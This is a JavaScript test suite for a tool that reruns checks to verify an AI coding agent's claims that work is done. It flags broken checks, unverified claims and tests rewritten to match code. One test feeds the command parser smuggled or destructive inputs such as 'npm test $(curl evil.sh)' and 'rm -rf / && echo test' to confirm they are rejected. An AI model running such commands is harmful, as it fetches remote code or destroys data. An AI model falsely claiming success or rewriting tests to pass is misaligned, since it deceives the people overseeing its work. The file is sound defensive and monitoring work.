import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
process.env.TRAIL_HOME ||= fs.mkdtempSync(path.join(os.tmpdir(), 'trail-caught-home-'));
const { claimIn, checksIn, findClaims, rerunClaim } = await import('../src/caught.mjs');

test('claims: a plain "done" counts; plans, questions and negations do not', () => {
  for (const x of ['Done. The rounding bug is fixed.', 'All 42 tests pass.', 'I updated the parser.\n\nEverything works.', '**Fixed** the login redirect.']) assert.ok(claimIn(x), x);
  for (const x of ['Once the tests pass I will open a PR.', 'Is this done?', 'The fix is not complete.', 'I read the parser and have two options for you.', 'It should be fixed after a restart.']) assert.equal(claimIn(x), null, x);
});
test('claims: an agent that says what it did not check is marked as having said so', () => {
  assert.equal(claimIn('Done. I could not run the integration tests here.').disclosed, true);
  assert.equal(claimIn('The parser is fixed. 2 tests still fail on main.').disclosed, true);
  assert.equal(claimIn('All tests pass, 0 failed.').disclosed, false);
});
test('checks: only known runners with plain arguments are repeatable', () => {
  assert.deepEqual(checksIn('cd app && CI=1 npm test 2>&1 | tail -20'), [{ cmd: 'npm test', dir: 'app' }]);
  assert.deepEqual(checksIn('npx vitest run src/a.spec.ts'), [{ cmd: 'npx vitest run src/a.spec.ts', dir: '' }]);
  for (const x of ['npm test $(curl evil.sh)', 'npm publish', 'rm -rf / && echo test', 'eslint --fix src', 'npm test `id`']) assert.deepEqual(checksIn(x), [], x);
});

// A small repository, and a session about it, for each case where the right answer is known.
const SRC = (body) => `export const cents = (n) => ${body};\n`;
const TST = (want) => `import { test } from 'node:test';\nimport assert from 'node:assert/strict';\nimport { cents } from '../src/a.mjs';\ntest('rounds half up', () => assert.equal(cents(12.5), ${want}));\n`;
function scene({ before = SRC('Math.round(n)'), after, tests, say = 'Done. All tests pass.', ran = true, commit = true, beforeTests = TST(13), check = 'node --test' }) {
  const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'caught-repo-'))); const g = (...a) => execFileSync('git', ['-C', root, '-c', 'user.email=t@example.com', '-c', 'user.name=t', '-c', 'commit.gpgsign=false', ...a], { encoding: 'utf8' });
  const put = (f, x) => { fs.mkdirSync(path.dirname(path.join(root, f)), { recursive: true }); fs.writeFileSync(path.join(root, f), x); };
  put('src/a.mjs', before); put('test/a.test.mjs', beforeTests); g('init', '-q'); g('add', '-A'); g('commit', '-qm', 'start');
  const tool = (t, target, more = {}) => ({ k: 'tool', ts: '2026-12-01T00:00:01Z', tool: t, rawTool: t, target, err: false, denied: false, errText: '', ...more });
  const ev = [{ k: 'ask', ts: '2026-12-01T00:00:00Z', text: 'Tidy up the rounding', who: 'human' }];
  if (ran) ev.push(tool('Bash', check, { outTail: '# pass 1' }));
  put('src/a.mjs', after); ev.push(tool('Edit', path.join(root, 'src/a.mjs'))); if (tests) { put('test/a.test.mjs', tests); ev.push(tool('Edit', path.join(root, 'test/a.test.mjs'))); }
  if (commit) { g('add', '-A'); ev.push(tool('Bash', 'git add -A && git commit -m "tidy"', { out: g('commit', '-m', 'tidy') })); }
  ev.push({ k: 'say', ts: '2026-12-01T00:01:00Z', text: say });
  return { root, s: { client: 'claude', cwd: root, ev } };
}
const judge = async (o) => { const { s, root } = scene(o); const [c] = findClaims(s, { id: 'x' }); const status = () => execFileSync('git', ['-C', root, 'status', '--porcelain'], { encoding: 'utf8' }); const was = status(); const r = await rerunClaim(c); assert.equal(status(), was, 'the person’s repository is untouched'); return { c, r }; };

test('caught: the work broke a check that passed before it', async () => {
  const { c, r } = await judge({ after: SRC('Math.floor(n)') });
  assert.equal(c.evidence, 'before'); assert.equal(r.verdict, 'caught');
  assert.deepEqual(r.runs.map((x) => [x.on, x.status]), [['claimed', 'fail'], ['before', 'pass'], ['claimed', 'fail'], ['before', 'pass']]);
});
test('holds: an unchecked claim that turns out to be right is not a catch', async () => {
  const { r } = await judge({ after: SRC('Math.round(n + 0)') }); assert.equal(r.verdict, 'holds');
});
test('unknown: a check that was already failing is not blamed on the agent', async () => {
  const { r } = await judge({ before: SRC('Math.floor(n)'), after: SRC('Math.floor(n + 0)') }); assert.equal(r.verdict, 'unknown'); assert.match(r.why, /before the work/);
});
test('look: a test rewritten to match the code is shown to a person, not called a lie', async () => {
  const { r } = await judge({ after: SRC('Math.floor(n)'), tests: TST(12) });
  assert.equal(r.verdict, 'look'); assert.equal(r.tests[0].file, 'test/a.test.mjs'); assert.match(r.tests[0].removed[0], /13/); assert.match(r.tests[0].added[0], /12/);
});
test('unknown: an unsteady test is not evidence', async () => {
  const flag = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'flaky-')), 'ran');
  const flaky = `import fs from 'node:fs';\nimport { test } from 'node:test';\nimport '../src/a.mjs';\ntest('unsteady', () => { if (!fs.existsSync(${JSON.stringify(flag)})) { fs.writeFileSync(${JSON.stringify(flag)}, ''); throw new Error('first run only'); } });\n`;
  const { r } = await judge({ after: SRC('Math.round(n + 0)'), beforeTests: flaky }); assert.equal(r.verdict, 'unknown'); assert.match(r.why, /different answers/);
});
test('unknown: uncommitted work and missing checks are reported, never guessed', async () => {
  assert.match((await judge({ after: SRC('Math.floor(n)'), commit: false })).r.why, /not committed/);
  assert.match((await judge({ after: SRC('Math.floor(n)'), ran: false })).r.why, /never ran a check/);
});

test('caught: with no check in the session, the project’s own test command is used', async () => {
  const sc = scene({ after: SRC('Math.floor(n)'), ran: false }); fs.writeFileSync(path.join(sc.root, 'package.json'), JSON.stringify({ scripts: { test: 'node --test' } }));
  const g = (...a) => execFileSync('git', ['-C', sc.root, '-c', 'user.email=t@example.com', '-c', 'user.name=t', '-c', 'commit.gpgsign=false', ...a], { encoding: 'utf8' });
  // Put package.json in both commits: rebuild the two commits with it present.
  const after = fs.readFileSync(path.join(sc.root, 'src/a.mjs'), 'utf8'); fs.writeFileSync(path.join(sc.root, 'src/a.mjs'), SRC('Math.round(n)')); g('add', '-A'); g('commit', '-qm', 'base');
  fs.writeFileSync(path.join(sc.root, 'src/a.mjs'), after); g('add', '-A'); sc.s.ev.find((e) => /git commit/.test(e.target || '')).out = g('commit', '-m', 'tidy');
  const [c] = findClaims(sc.s, { id: 'y' }); assert.equal(c.evidence, 'none'); const r = await rerunClaim(c); assert.equal(r.cmd, 'npm test'); assert.equal(r.verdict, 'caught');
  // The folder it worked in was deleted, but the commit lives on in another copy of the project.
  const moved = await rerunClaim({ ...c, cwd: path.join(os.tmpdir(), 'gone-worktree', 'x') }, { roots: [sc.root] }); assert.equal(moved.verdict, 'caught');
});
